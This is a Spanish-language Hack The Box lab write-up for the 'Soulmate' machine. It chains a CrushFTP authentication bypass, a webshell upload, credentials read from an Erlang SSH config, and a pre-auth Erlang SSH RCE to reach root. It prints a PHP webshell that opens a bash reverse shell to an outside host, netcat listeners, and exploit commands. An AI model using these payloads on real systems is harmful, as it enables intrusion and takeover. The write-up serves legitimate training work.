---
title: "HTB Soulmate - Write-Up"
date: 2026-12-02
categories: [Hack The Box]
tags: [crushftp, cve-2025-31161, auth-bypass, file-manager-rce, erlang-ssh, cve-2025-32433, ssh-tunneling, privesc]
---

Write-up de **Soulmate**, máquina Linux de Hack The Box. El camino: un vhost de administración de CrushFTP vulnerable a bypass de autenticación, exploración del VFS como administrador para localizar el código fuente de la web de producción, RCE subiendo una webshell directamente a través del propio gestor de archivos de CrushFTP, credenciales filtradas en el arranque de un demonio SSH escrito en Erlang, y escalada final a root explotando ese mismo servicio vía túnel SSH (CVE-2025-32433).

## Fase 1 — Reconocimiento

```bash
nmap -p- --open -sS --min-rate 4000 -vvv -n -Pn -T4 10.129.231.23 -oG allPorts
nmap -sVC -p22,80 -oN targeted 10.129.231.23
```

```
22/tcp open  ssh   OpenSSH 8.9p1 Ubuntu 3ubuntu0.13
80/tcp open  http  nginx 1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://soulmate.htb/
```

```bash
echo "10.129.231.23 soulmate.htb" | sudo tee -a /etc/hosts
```

![Página principal de la aplicación web Soulmate](/assets/images/tech-bites/soulmate/01-soulmate-landing.png)

Una web de citas normal y corriente en el vhost principal. Nada interesante a simple vista, así que toca buscar vhosts adicionales.

## Fase 2 — Descubrimiento de vhost: CrushFTP expuesto

```bash
wfuzz -c -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -H "Host: FUZZ.soulmate.htb" --hh <TAMAÑO_DEFAULT> http://soulmate.htb
```

> **Nota:** con `wfuzz`/`ffuf` en modo vhost, el `FUZZ` va en la cabecera `Host`, nunca en la URL — apuntando siempre a la IP o al dominio base, no a `FUZZ.soulmate.htb` directamente (eso produce un error de resolución DNS).

Aparece un nuevo vhost: `ftp.soulmate.htb`, una instancia de **CrushFTP**.

![Pantalla de login de CrushFTP](/assets/images/tech-bites/soulmate/02-crushftp-login.png)

La versión se identifica por la cadena de cache-busting en los assets del código fuente:

```
<script type=module crossorigin src="/WebInterface/new-ui/assets/app/components/loader2.js?v=11.W.657-2025_03_08_07_52"></script>
```

`11.W.657`, compilada el 8 de marzo de 2025. Esa fecha de build encaja con el rango afectado por **CVE-2025-31161**, un bypass de autenticación en CrushFTP 11.0.0–11.3.0 que permite hacerse con la cuenta `crushadmin`.

## Fase 3 — CVE-2025-31161: bypass de autenticación

```bash
git clone https://github.com/Immersive-Labs-Sec/CVE-2025-31161
python3 exploit.py --host ftp.soulmate.htb --port 80 --user crushadmin --new-password <pass> --target-user test --new-user-password <pass>
```

El exploit crea un nuevo usuario (`test`) con privilegios de administrador sin necesidad de credenciales previas. Con él, acceso directo al panel de administración.

![Pestañas del navegador tras entrar al panel de administración de CrushFTP](/assets/images/tech-bites/soulmate/03-crushftp-admin-tabs.png)

> **Importante:** como administrador, el panel intenta ofrecer "Scheduled Tasks" para ejecutar comandos directamente, pero CrushFTP bloquea esa función con `This is an Enterprise License feature` — no es un error, es una limitación de licencia. Hay que buscar otra vía.

## Fase 4 — Enumeración del VFS: localizando el código de producción

```bash
# User Manager → seleccionar cada usuario existente (ben, crushadmin, default, jenna, TempAccount, test) → pestaña VFS
```

![Panel VFS de CrushFTP: Server's Files a la izquierda, User's Stuff y permisos a la derecha](/assets/images/tech-bites/soulmate/04-crushftp-vfs-panel.png)

El usuario recién creado no tiene nada mapeado ("User's Stuff" vacío), pero revisando los usuarios preexistentes (`ben`, `jenna`) aparecen tres shares: `ben`, `IT` y **`webProd`** — el código fuente de la aplicación web de producción.

```bash
# Files → navegar al share webProd → descargar como archive.zip
unzip archive.zip -d webProd_src
grep -riE "pass|user|db_|mysql|pdo|key" webProd_src/
```

## Fase 5 — Descartado: file upload en `profile.php`

Auditando el código descargado, `profile.php` valida la subida de foto de perfil solo por extensión:

```php
$fileExtension = pathinfo($_FILES['profile_pic']['name'], PATHINFO_EXTENSION);
$allowedTypes = ['jpg', 'jpeg', 'png', 'gif'];
```

![Formulario de subida de foto de perfil en la aplicación Soulmate](/assets/images/tech-bites/soulmate/05-profile-upload-form.png)

> **Descartado — bypass de extensión vía `profile.php`:** esta ruta (doble extensión `shell.php.jpg`, guardado en `assets/images/profiles/`) es una vulnerabilidad real en el código, pero no hizo falta explotarla. El VFS de CrushFTP ya daba acceso de escritura directo a `webProd`, que resultó ser exactamente la raíz web de la aplicación — mucho más directo subir ahí la webshell desde el propio gestor de archivos del panel.

## Fase 6 — RCE: subida directa de webshell vía CrushFTP

Con el share `webProd` mapeado a la raíz del sitio, basta con usar el botón **Add files / Upload** del gestor de archivos de CrushFTP para dejar la webshell junto al resto del código de la aplicación:

```php
<?php system("bash -c 'bash -i >& /dev/tcp/10.10.14.44/8000 0>&1'"); ?>
```

![Listado del share webProd en CrushFTP, con shell.php y shell2.php junto al resto del código de la aplicación](/assets/images/tech-bites/soulmate/06-webprod-shell-upload.png)

![Contenido de shell.php visto por terminal](/assets/images/tech-bites/soulmate/07-shell-php-payload.png)

> **Nota:** `shell2.php` es el mismo payload subido una segunda vez, sin ninguna variación.

```bash
nc -lvnp 8000
```

![Pestaña del navegador apuntando a http://soulmate.htb/shell2.php](/assets/images/tech-bites/soulmate/08-browser-shell2-url.png)

Visitar la URL del archivo subido dispara la reverse shell:

![Netcat recibiendo la conexión como www-data](/assets/images/tech-bites/soulmate/09-www-data-shell.png)

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

### Flag de usuario (parte 1): localizando el servicio Erlang

Con LinPEAS se detectan tres artefactos añadidos por el usuario y una pista de proceso corriendo como root:

```bash
./linpeas.sh > /tmp/linpeas_output.txt
```

```
/usr/local/sbin/erlang_login_wrapper
/usr/local/lib/erlang_login/login.escript
/usr/local/lib/erlang_login/start.escript
```

Leyendo esos scripts (`login.escript`, `start.escript`, `erlang_login_wrapper`) solo se encuentra lógica de logging (`logger`, `session.log`) — ninguno contiene credenciales. La contraseña aparece en el propio código de arranque del demonio SSH de Erlang, en la línea de configuración de autenticación:

```erlang
{auth_methods, "publickey,password"},
{user_passwords, [{"ben", "HouseH0ldings998"}]},
```

```bash
ss -tlnp
# LISTEN 0 5 127.0.0.1:2222 0.0.0.0:*
```

Un servicio SSH adicional, de Erlang, escuchando solo en localhost en el puerto 2222 — explica por qué el proceso corre como root y confirma la credencial de `ben`.

## Fase 7 — Movimiento lateral: SSH como `ben`

```bash
ssh ben@10.129.231.23
# password: HouseH0ldings998
```

```bash
cat ~/user.txt
```

## Fase 8 — CVE-2025-32433: RCE en el SSH de Erlang vía túnel

El puerto 2222 solo escucha en `127.0.0.1` de la víctima, así que hace falta un túnel SSH para alcanzarlo desde Kali:

```bash
ssh -L 2222:127.0.0.1:2222 ben@10.129.231.23
```

```bash
nmap -sV -p2222 127.0.0.1
```

```
SF-Port2222-TCP:V=7.98%I=7%D=12/2%Time=6B106936%P=x86_64-pc-linux-gnu%r(NULL,16,"SSH-2\.0-Erlang/5\.2\.9\r\n");
```

Banner `SSH-2.0-Erlang/5.2.9`, vulnerable a **CVE-2025-32433**: ejecución remota de comandos pre-autenticación en el demonio SSH de Erlang/OTP.

> **Descartado:** lanzar el exploit directamente contra `10.129.231.23:22` (el `banner` recibido fue `SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.13` — ese es el SSH normal del sistema, no el de Erlang). Hay que apuntar al túnel local, puerto 2222.

```bash
python3 cve-2025-32433.py 127.0.0.1 --shell --lhost 10.10.14.44 --lport 4444
```

```bash
nc -lvnp 4444
```

![Terminal ejecutando el exploit CVE-2025-32433 y recibiendo shell de root](/assets/images/tech-bites/soulmate/10-cve-2025-32433-root.png)

```
uid=0(root) gid=0(root) groups=0(root)
```

El servicio Erlang corre como root, así que el RCE pre-auth da directamente una shell de root.

### Flag de root

```bash
cat /root/root.txt
```

## Conclusión

Soulmate encadena una superficie de administración (CrushFTP) con un bypass de autenticación público, cuyo verdadero valor no está en la RCE que ofrecía su propia interfaz (bloqueada por licencia) sino en el acceso de lectura/escritura al VFS: ahí aparece mapeada la raíz web real de la aplicación, lo que convierte cualquier vulnerabilidad de subida de archivos del lado de la web en innecesaria — basta con escribir directamente con las herramientas del propio FTP. El resto de la cadena es un ejemplo de cómo un servicio "casero" (un SSH escrito a medida en Erlang) termina siendo el eslabón más débil: expone su contraseña en su propio código de arranque y, encima, corre una versión de Erlang/OTP con una CVE de RCE pre-autenticación conocida.
